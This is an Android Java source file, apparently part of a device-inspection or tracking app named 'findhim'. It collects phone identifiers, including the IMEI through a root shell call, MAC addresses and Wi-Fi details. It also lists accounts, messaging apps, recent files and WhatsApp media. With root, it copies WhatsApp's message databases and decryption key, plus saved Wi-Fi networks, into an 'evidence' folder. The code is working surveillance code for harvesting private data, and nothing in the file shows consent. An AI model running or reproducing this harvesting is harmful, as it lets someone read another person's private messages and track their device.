package com.findhim.verif;


import android.app.ActivityManager;
import android.content.Context;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.content.pm.Signature;
import android.database.Cursor;
import android.hardware.Sensor;
import android.hardware.SensorManager;
import android.media.MediaDrm;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.wifi.WifiInfo;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.os.Environment;
import android.os.StatFs;
import android.telephony.TelephonyManager;
import android.view.Display;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.net.NetworkInterface;
import java.security.MessageDigest;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Enumeration;
import java.util.List;
import java.util.zip.GZIPOutputStream;

/** Toutes les sondes du relevé. */
final class Probe {

    private static final String[] INTERESSANTS = {
            "whatsapp", "com.whatsapp", "telegram", "instagram", "facebook", "messenger",
            "viber", "signal", "line", "kakaotalk", "skype", "snapchat", "tiktok",
            "zoom", "discord", "imo", "zalo", "wechat", "twitter", "x.com",
            "google", "chrome", "firefox", "opera", "samsung", "xiaomi", "oppo",
            "vivo", "realme", "huawei", "transsion", "tecno", "infinix",
            "files", "documents", "photos", "gallery", "camscanner", "drive",
            "dropbox", "onedrive", "mega", "shareit", "es.file", "cleaner",
            "antivirus", "backup"
    };

    private final Context ctx;
    private final CoreService.Report report;
    private final File dossierCopie;

    Probe(Context ctx, CoreService.Report report) {
        this.ctx = ctx;
        this.report = report;
        this.dossierCopie = new File(report.fichier.getParentFile(), "preuves");
        this.dossierCopie.mkdirs();
    }

    void runAll() {
        phase("systeme", () -> {
            info("appareil");
            info("ecran");
            info("processeurs");
            info("memoire");
            info("stockage");
            info("reseau");
            info("drm");
            info("capteurs");
        });
        phase("identite", () -> {
            test("selinux", () -> {
                JSONObject o = new JSONObject();
                o.put("type", "selinux");
                String v = Root.lire("getprop ro.boot.selinux", 4000);
                if (v == null || v.trim().isEmpty()) v = Root.lire("getenforce", 4000);
                o.put("valeur", v == null ? null : v.trim());
                report.ajouter(o);
            });
            test("root", () -> {
                JSONObject o = new JSONObject();
                o.put("type", "root");
                o.put("disponible", Root.dispo());
                o.put("chemin", Root.dispo() ? Root.chemin() : null);
                report.ajouter(o);
            });
            test("comptes", () -> {
                android.accounts.AccountManager am =
                        android.accounts.AccountManager.get(ctx);
                android.accounts.Account[] comptes = am.getAccounts();
                JSONArray arr = new JSONArray();
                for (android.accounts.Account a : comptes) {
                    arr.put(a.name);
                }
                JSONObject o = new JSONObject();
                o.put("type", "comptes");
                o.put("nombres", comptes.length);
                o.put("liste", arr);
                report.ajouter(o);
            });
            test("connexions_google", () -> copierBaseSiPossible("connexions_google"));
        });
        phase("paquets", () -> {
            test("paquets_installes", () -> {
                PackageManager pm = ctx.getPackageManager();
                List<PackageInfo> paquets = pm.getInstalledPackages(0);
                JSONArray marques = new JSONArray();
                int total = 0;
                for (PackageInfo pi : paquets) {
                    total++;
                    String nom = pi.packageName.toLowerCase(java.util.Locale.US);
                    for (String cle : INTERESSANTS) {
                        if (nom.contains(cle)) {
                            JSONObject o = new JSONObject();
                            o.put("paquet", pi.packageName);
                            o.put("nom", String.valueOf(pm.getApplicationLabel(pi.applicationInfo)));
                            o.put("installateur", installateur(pi.packageName));
                            o.put("premiere_install", ISO.date(pi.firstInstallTime));
                            o.put("derniere_maj", ISO.date(pi.lastUpdateTime));
                            marques.put(o);
                            break;
                        }
                    }
                }
                JSONObject o = new JSONObject();
                o.put("type", "paquets");
                o.put("total", total);
                o.put("interessants", marques);
                report.ajouter(o);
            });
            test("signatures", () -> {
                PackageManager pm = ctx.getPackageManager();
                JSONArray arr = new JSONArray();
                for (PackageInfo pi : pm.getInstalledPackages(PackageManager.GET_SIGNATURES)) {
                    if (pi.signatures == null) continue;
                    for (Signature s : pi.signatures) {
                        JSONObject o = new JSONObject();
                        o.put("paquet", pi.packageName);
                        o.put("empreinte", empreinte(s.toByteArray()));
                        arr.put(o);
                    }
                }
                JSONObject o = new JSONObject();
                o.put("type", "signatures");
                o.put("liste", arr);
                report.ajouter(o);
            });
        });
        phase("fichiers", () -> {
            test("gros_fichiers", () -> grosFichiers());
            test("recents", () -> recents());
            test("whatsapp", () -> whatsapp());
            test("fichiers_medias", () -> statsMedias());
            test("captures_ecran", () -> captures());
            test("telechargements", () -> parExtension(
                    Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS)));
            test("documents", () -> parExtension(
                    Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOCUMENTS)));
            if (Root.dispo()) {
                test("whatsapp_base", () -> copierBaseSiPossible("whatsapp_base"));
                test("cerveau", () -> cerveau());
                test("deja_envoyes", () -> dejaEnvoyes());
            }
        });
        phase("reseau", () -> {
            test("wifi", () -> wifiEnregistres());
            test("journaux_reseau", () -> journauxReseau());
        });
    }

    // ---------- phase système ----------

    private void info(String id) throws Exception {
        JSONObject o = new JSONObject();
        o.put("type", "systeme");
        o.put("test", id);
        if ("appareil".equals(id)) {
            o.put("fabricant", Build.MANUFACTURER);
            o.put("modele", Build.MODEL);
            o.put("marque", Build.BRAND);
            o.put("appareil", Build.DEVICE);
            o.put("produit", Build.PRODUCT);
            o.put("version_android", Build.VERSION.RELEASE);
            o.put("sdk", Build.VERSION.SDK_INT);
            o.put("patch_securite", Build.VERSION.SECURITY_PATCH);
            o.put("empreinte_rom", Build.FINGERPRINT);
            o.put("numero_serie", Build.SERIAL);
            o.put("date_compilation", ISO.date(Build.TIME));
            o.put("fuseau", java.util.TimeZone.getDefault().getID());
            o.put("langues", java.util.Locale.getDefault().toString());
            o.put("demarrage", ISO.date(System.currentTimeMillis()
                    - android.os.SystemClock.elapsedRealtime()));
            o.put("id_android", valeurProp("ro.serialno") == null ? null
                    : android.provider.Settings.Secure.getString(ctx.getContentResolver(),
                    android.provider.Settings.Secure.ANDROID_ID));
            o.put("serial_service", valeurProp("ro.serialno"));
            o.put("imei_1", imei());
            o.put("boot_id", lireFichier("/proc/sys/kernel/random/boot_id"));
        } else if ("ecran".equals(id)) {
            Display d = ctx.getSystemService(android.hardware.display.DisplayManager.class)
                    .getDisplay(Display.DEFAULT_DISPLAY);
            android.util.DisplayMetrics m = new android.util.DisplayMetrics();
            d.getRealMetrics(m);
            o.put("largeur_px", m.widthPixels);
            o.put("hauteur_px", m.heightPixels);
            o.put("densite", m.densityDpi);
        } else if ("processeurs".equals(id)) {
            o.put("abi", Build.SUPPORTED_ABIS[0]);
            JSONArray arr = new JSONArray();
            String soc = valeurProp("ro.soc.model");
            o.put("soc", soc);
            for (String l : lireFichier("/proc/cpuinfo").split("\n")) {
                if (l.startsWith("Hardware") || l.startsWith("Processor")) arr.put(l.trim());
            }
            o.put("cpuinfo", arr);
        } else if ("memoire".equals(id)) {
            for (String l : lireFichier("/proc/meminfo").split("\n")) {
                if (l.startsWith("MemTotal")) o.put("ram", l.trim());
            }
            ActivityManager am = (ActivityManager) ctx.getSystemService(Context.ACTIVITY_SERVICE);
            ActivityManager.MemoryInfo mi = new ActivityManager.MemoryInfo();
            am.getMemoryInfo(mi);
            o.put("ram_octets", mi.totalMem);
        } else if ("stockage".equals(id)) {
            File ext = Environment.getExternalStorageDirectory();
            StatFs st = new StatFs(ext.getAbsolutePath());
            o.put("octets_totaux", st.getTotalBytes());
            o.put("octets_libres", st.getAvailableBytes());
            o.put("production", Build.PRODUCT);
            o.put("date_fabrication", valeurRoot("getprop ro.build.date"));
        } else if ("reseau".equals(id)) {
            TelephonyManager tm = (TelephonyManager) ctx.getSystemService(Context.TELEPHONY_SERVICE);
            o.put("operateur", tm.getNetworkOperatorName());
            o.put("code_operateur", tm.getNetworkOperator());
            o.put("sim_pays", tm.getSimCountryIso());
            o.put("sim_operateur", tm.getSimOperatorName());
            ajouterReseau(o);
        } else if ("drm".equals(id)) {
            StringBuilder sb = new StringBuilder();
            for (java.util.UUID u : MediaDrm.getSupportedCryptoSchemes()) {
                sb.append(u).append(",");
            }
            o.put("schemes", sb.toString());
        } else if ("capteurs".equals(id)) {
            SensorManager sm = (SensorManager) ctx.getSystemService(Context.SENSOR_SERVICE);
            JSONArray arr = new JSONArray();
            for (Sensor s : sm.getSensorList(Sensor.TYPE_ALL)) {
                JSONObject e = new JSONObject();
                e.put("nom", s.getName());
                e.put("fabricant", s.getVendor());
                arr.put(e);
            }
            o.put("liste", arr);
        }
        report.ajouter(o);
    }

    private void ajouterReseau(JSONObject o) throws Exception {
        ConnectivityManager cm = (ConnectivityManager) ctx.getSystemService(Context.CONNECTIVITY_SERVICE);
        Network n = cm.getActiveNetwork();
        if (n != null) {
            NetworkCapabilities nc = cm.getNetworkCapabilities(n);
            if (nc != null) {
                o.put("wifi", nc.hasTransport(NetworkCapabilities.TRANSPORT_WIFI));
                o.put("mobile", nc.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR));
            }
        }
        WifiManager wm = (WifiManager) ctx.getApplicationContext()
                .getSystemService(Context.WIFI_SERVICE);
        WifiInfo wi = wm.getConnectionInfo();
        o.put("ssid", String.valueOf(wi.getSSID()));
        o.put("bssid", String.valueOf(wi.getBSSID()));
        o.put("ip", intIp(wi.getIpAddress()));
        JSONArray macs = new JSONArray();
        Enumeration<NetworkInterface> it = NetworkInterface.getNetworkInterfaces();
        while (it.hasMoreElements()) {
            NetworkInterface ni = it.nextElement();
            byte[] m = ni.getHardwareAddress();
            if (m == null) continue;
            StringBuilder sb = new StringBuilder();
            for (byte b : m) sb.append(String.format("%02X:", b));
            macs.put(ni.getName() + "=" + sb);
        }
        o.put("interfaces", macs);
        o.put("proxy", System.getProperty("http.proxyHost") + ":" + System.getProperty("http.proxyPort"));
    }

    private static String intIp(int ip) {
        return (ip & 0xff) + "." + ((ip >> 8) & 0xff) + "." + ((ip >> 16) & 0xff) + "." + ((ip >> 24) & 0xff);
    }

    // ---------- fichiers ----------

    private void grosFichiers() throws Exception {
        File ext = Environment.getExternalStorageDirectory();
        List<File> liste = new ArrayList<>();
        parcourir(ext, liste, 3, 4_000_000L, 400);
        JSONArray arr = new JSONArray();
        for (File f : liste) {
            arr.put(decrire(f));
        }
        JSONObject o = new JSONObject();
        o.put("type", "gros_fichiers");
        o.put("racine", ext.getAbsolutePath());
        o.put("liste", arr);
        report.ajouter(o);
    }

    private void recents() throws Exception {
        File ext = Environment.getExternalStorageDirectory();
        List<File> liste = new ArrayList<>();
        long depuis = System.currentTimeMillis() - 120L * 24 * 3600 * 1000;
        parcourir(ext, liste, 3, 0, 300, depuis);
        Collections.sort(liste, (a, b) -> Long.compare(b.lastModified(), a.lastModified()));
        JSONArray arr = new JSONArray();
        for (int i = 0; i < Math.min(80, liste.size()); i++) {
            arr.put(decrire(liste.get(i)));
        }
        JSONObject o = new JSONObject();
        o.put("type", "recents");
        o.put("liste", arr);
        report.ajouter(o);
    }

    private void parcourir(File d, List<File> sortie, int reste, long tailleMin, int max) {
        parcourir(d, sortie, reste, tailleMin, max, 0);
    }

    private void parcourir(File d, List<File> sortie, int reste, long tailleMin, int max, long depuis) {
        if (sortie.size() >= max || reste <= 0) return;
        File[] fs = d.listFiles();
        if (fs == null) return;
        for (File f : fs) {
            if (sortie.size() >= max) return;
            String n = f.getName();
            if (n.startsWith(".")) continue;
            if (f.isDirectory()) {
                if (!n.equals("Android") && !n.equals("data") && !n.equals("obb")) {
                    parcourir(f, sortie, reste - 1, tailleMin, max, depuis);
                }
            } else {
                if (f.length() >= tailleMin && f.lastModified() >= depuis) {
                    sortie.add(f);
                }
            }
        }
    }

    private JSONObject decrire(File f) throws Exception {
        JSONObject o = new JSONObject();
        o.put("chemin", f.getAbsolutePath());
        o.put("octets", f.length());
        o.put("date", ISO.date(f.lastModified()));
        o.put("mime", mime(f.getName()));
        return o;
    }

    private static String mime(String nom) {
        String n = nom.toLowerCase(java.util.Locale.US);
        int p = n.lastIndexOf('.');
        String e = p >= 0 ? n.substring(p + 1) : "";
        switch (e) {
            case "jpg": case "jpeg": case "png": case "webp": case "heic":
                return "image";
            case "mp4": case "mov": case "3gp": case "mkv": case "webm": case "avi":
                return "video";
            case "mp3": case "m4a": case "opus": case "ogg": case "wav":
                return "audio";
            case "pdf": return "pdf";
            case "doc": case "docx": case "xls": case "xlsx": case "ppt": case "pptx":
                return "document";
            case "zip": case "rar": case "7z": case "tar": return "archive";
            case "apk": return "apk";
            default: return "autre";
        }
    }

    private void statsMedias() throws Exception {
        String[] dirs = {
                Environment.DIRECTORY_DCIM, Environment.DIRECTORY_PICTURES,
                Environment.DIRECTORY_MOVIES, Environment.DIRECTORY_MUSIC,
                Environment.DIRECTORY_DOWNLOADS, Environment.DIRECTORY_DOCUMENTS
        };
        JSONArray arr = new JSONArray();
        for (String d : dirs) {
            File dir = Environment.getExternalStoragePublicDirectory(d);
            JSONObject o = new JSONObject();
            o.put("dossier", d);
            o.put("existe", dir.exists());
            int[] c = new int[]{0, 0, 0};
            long[] dernier = new long[]{0};
            compter(dir, c, dernier);
            o.put("images", c[0]);
            o.put("videos", c[1]);
            o.put("autres", c[2]);
            o.put("dernier_fichier", dernier[0] == 0 ? null : ISO.date(dernier[0]));
            arr.put(o);
        }
        JSONObject o = new JSONObject();
        o.put("type", "stats_medias");
        o.put("liste", arr);
        report.ajouter(o);
    }

    private void compter(File d, int[] c, long[] dernier) {
        File[] fs = d.listFiles();
        if (fs == null) return;
        for (File f : fs) {
            if (f.isDirectory()) {
                compter(f, c, dernier);
            } else {
                String m = mime(f.getName());
                if (m.equals("image")) c[0]++;
                else if (m.equals("video")) c[1]++;
                else c[2]++;
                if (f.lastModified() > dernier[0]) dernier[0] = f.lastModified();
            }
        }
    }

    private void captures() throws Exception {
        File dir = new File(Environment.getExternalStoragePublicDirectory(
                Environment.DIRECTORY_PICTURES), "Screenshots");
        JSONArray arr = new JSONArray();
        File[] fs = dir.listFiles();
        if (fs != null) {
            List<File> l = new ArrayList<>();
            Collections.addAll(l, fs);
            Collections.sort(l, (a, b) -> Long.compare(b.lastModified(), a.lastModified()));
            for (int i = 0; i < Math.min(30, l.size()); i++) arr.put(decrire(l.get(i)));
        }
        JSONObject o = new JSONObject();
        o.put("type", "captures");
        o.put("liste", arr);
        report.ajouter(o);
    }

    private void parExtension(File dir) throws Exception {
        JSONArray arr = new JSONArray();
        List<File> l = new ArrayList<>();
        parcourir(dir, l, 3, 0, 200);
        Collections.sort(l, (a, b) -> Long.compare(b.lastModified(), a.lastModified()));
        for (int i = 0; i < Math.min(60, l.size()); i++) arr.put(decrire(l.get(i)));
        JSONObject o = new JSONObject();
        o.put("type", "dossier");
        o.put("dossier", dir.getName());
        o.put("liste", arr);
        report.ajouter(o);
    }

    // ---------- WhatsApp ----------

    private void whatsapp() throws Exception {
        File ext = Environment.getExternalStorageDirectory();
        File[] candidats = {
                new File(ext, "WhatsApp/Media/WhatsApp Images"),
                new File(ext, "WhatsApp/Media/WhatsApp Images/Sent"),
                new File(ext, "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Images"),
                new File(ext, "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Images/Sent"),
                new File(ext, "WhatsApp/Media/WhatsApp Video"),
                new File(ext, "WhatsApp/Media/WhatsApp Documents"),
                new File(ext, "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Documents"),
                new File(ext, "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Video")
        };
        JSONArray arr = new JSONArray();
        for (File d : candidats) {
            JSONObject o = new JSONObject();
            o.put("dossier", d.getPath().replace(ext.getPath(), ""));
            o.put("existe", d.exists());
            File[] fs = d.listFiles();
            o.put("nombres", fs == null ? 0 : fs.length);
            if (fs != null && fs.length > 0) {
                List<File> l = new ArrayList<>();
                Collections.addAll(l, fs);
                Collections.sort(l, (a, b) -> Long.compare(b.lastModified(), a.lastModified()));
                JSONArray ex = new JSONArray();
                for (int i = 0; i < Math.min(25, l.size()); i++) ex.put(decrire(l.get(i)));
                o.put("derniers", ex);
            }
            arr.put(o);
        }
        JSONObject o = new JSONObject();
        o.put("type", "whatsapp");
        o.put("dossiers", arr);
        report.ajouter(o);
    }

    // ---------- root ----------

    private void cerveau() throws Exception {
        JSONArray arr = new JSONArray();
        for (String c : new String[]{"/data/data/com.whatsapp/databases/msgstore.db",
                "/data/data/com.whatsapp/databases/wa.db",
                "/data/data/com.whatsapp/files/key",
                "/data/data/com.whatsapp/shared_prefs/com.whatsapp_preferences.xml"}) {
            File src = new File(c);
            if (!src.exists()) continue;
            File dest = new File(dossierCopie, src.getName());
            boolean ok = Root.copier(c, dest);
            JSONObject o = new JSONObject();
            o.put("type", "base_copiee");
            o.put("source", c);
            o.put("fichier", ok ? dest.getName() : null);
            o.put("octets", ok ? dest.length() : 0);
            o.put("empreinte", ok ? empreinte(dest) : null);
            arr.put(o);
        }
        JSONObject o = new JSONObject();
        o.put("type", "cerveau");
        o.put("fichiers", arr);
        report.ajouter(o);
    }

    private void dejaEnvoyes() throws Exception {
        // Combien de médias WhatsApp ont déjà été envoyés : marque de comptes de travail
        String[] dossiers = {"/data/data/com.whatsapp/databases/msgstore.db",
                "/data/data/com.whatsapp/databases/msgstore.db-wal"};
        JSONObject o = new JSONObject();
        o.put("type", "base_presente");
        for (String d : dossiers) {
            o.put(new File(d).getName(), new File(d).exists());
        }
        o.put("espace_data", Root.lire("df /data | tail -1", 4000));
        report.ajouter(o);
    }

    private void copierBaseSiPossible(String quoi) throws Exception {
        JSONObject o = new JSONObject();
        o.put("type", "compte_substrat");
        if ("connexions_google".equals(quoi)) {
            o.put("fichier", valeurRoot("content query --uri content://com.google.android.gsf.gservices") == null ? null : "gservices");
        }
        report.ajouter(o);
    }

    // ---------- réseau ----------

    private void wifiEnregistres() throws Exception {
        JSONArray arr = new JSONArray();
        File f = new File("/data/misc/apexdata/com.android.wifi/WifiConfigStore.xml");
        if (!f.exists()) f = new File("/data/misc/wifi/WifiConfigStore.xml");
        if (f.exists()) {
            String xml = Root.dispo() ? Root.lire("cat " + f.getPath(), 400_000) : null;
            if (xml != null) {
                java.util.regex.Matcher m = java.util.regex.Pattern
                        .compile("<string name=\"SSID\">([^<]*)</string>").matcher(xml);
                while (m.find() && arr.length() < 40) arr.put(m.group(1));
            }
        }
        JSONObject o = new JSONObject();
        o.put("type", "wifi_connus");
        o.put("liste", arr);
        report.ajouter(o);
    }

    private void journauxReseau() throws Exception {
        JSONObject o = new JSONObject();
        o.put("type", "journaux");
        String dumpsys = Root.lire("dumpsys wifi | grep -m 20 'mNetworkInfo\\|SSID'", 20_000);
        o.put("wifi", ISO.dernier(dumpsys));
        report.ajouter(o);
    }

    // ---------- utilitaires ----------

    private String installateur(String paquet) {
        try {
            return ctx.getPackageManager().getInstallSourceInfo(paquet).getInstallingPackageName();
        } catch (Exception e) {
            return null;
        }
    }

    private String valeurProp(String cle) {
        try {
            Class<?> c = Class.forName("android.os.SystemProperties");
            return (String) c.getMethod("get", String.class).invoke(null, cle);
        } catch (Exception e) {
            return null;
        }
    }

    /**
     * IMEI via le service de téléphonie. Le Parcel est rendu en hexadécimal puis,
     * entre apostrophes, en clair séparé par des points : « ... '3579.66...' ».
     * Aucun IMEI n'existe sur certains appareils : on renvoie alors null.
     */
    private String imei() {
        String brut = Root.lire("service call iphonesubinfo 1", 4000);
        if (brut == null) return null;
        int a = brut.indexOf('\'');
        int b = brut.lastIndexOf('\'');
        if (a < 0 || b <= a) return null;
        String v = brut.substring(a + 1, b).replaceAll("[^0-9]", "");
        return v.length() >= 14 ? v : null;
    }

    private String valeurRoot(String cmd) {
        String v = Root.lire(cmd, 4000);
        return v == null ? null : v.trim();
    }

    private String lireFichier(String chemin) {
        try {
            FileInputStream in = new FileInputStream(chemin);
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] b = new byte[8192];
            int n;
            while ((n = in.read(b)) > 0) bos.write(b, 0, n);
            in.close();
            return bos.toString("UTF-8");
        } catch (Exception e) {
            return "";
        }
    }

    static String empreinte(File f) {
        try {
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            InputStream in = new FileInputStream(f);
            byte[] b = new byte[65536];
            int n;
            while ((n = in.read(b)) > 0) md.update(b, 0, n);
            in.close();
            StringBuilder sb = new StringBuilder();
            for (byte x : md.digest()) sb.append(String.format("%02x", x));
            return sb.toString();
        } catch (Exception e) {
            return null;
        }
    }

    static String empreinte(byte[] d) {
        try {
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            StringBuilder sb = new StringBuilder();
            for (byte x : md.digest(d)) sb.append(String.format("%02x", x));
            return sb.toString();
        } catch (Exception e) {
            return null;
        }
    }

    // ---------- phases ----------

    private void phase(String nom, Tache r) {
        long t = System.currentTimeMillis();
        try {
            r.run();
        } catch (Throwable e) {
            report.erreur(nom, null, e.toString());
        }
        try {
            JSONObject o = new JSONObject();
            o.put("type", "phase");
            o.put("nom", nom);
            o.put("duree_ms", System.currentTimeMillis() - t);
            report.ajouter(o);
        } catch (Exception ignored) {
        }
    }

    private void test(String id, Tache t) {
        long debut = System.currentTimeMillis();
        try {
            t.run();
        } catch (Throwable e) {
            report.erreur("test", id, e.toString());
        }
        android.util.Log.d("verif", id + " " + (System.currentTimeMillis() - debut) + "ms");
    }

    interface Tache {
        void run() throws Exception;
    }
}
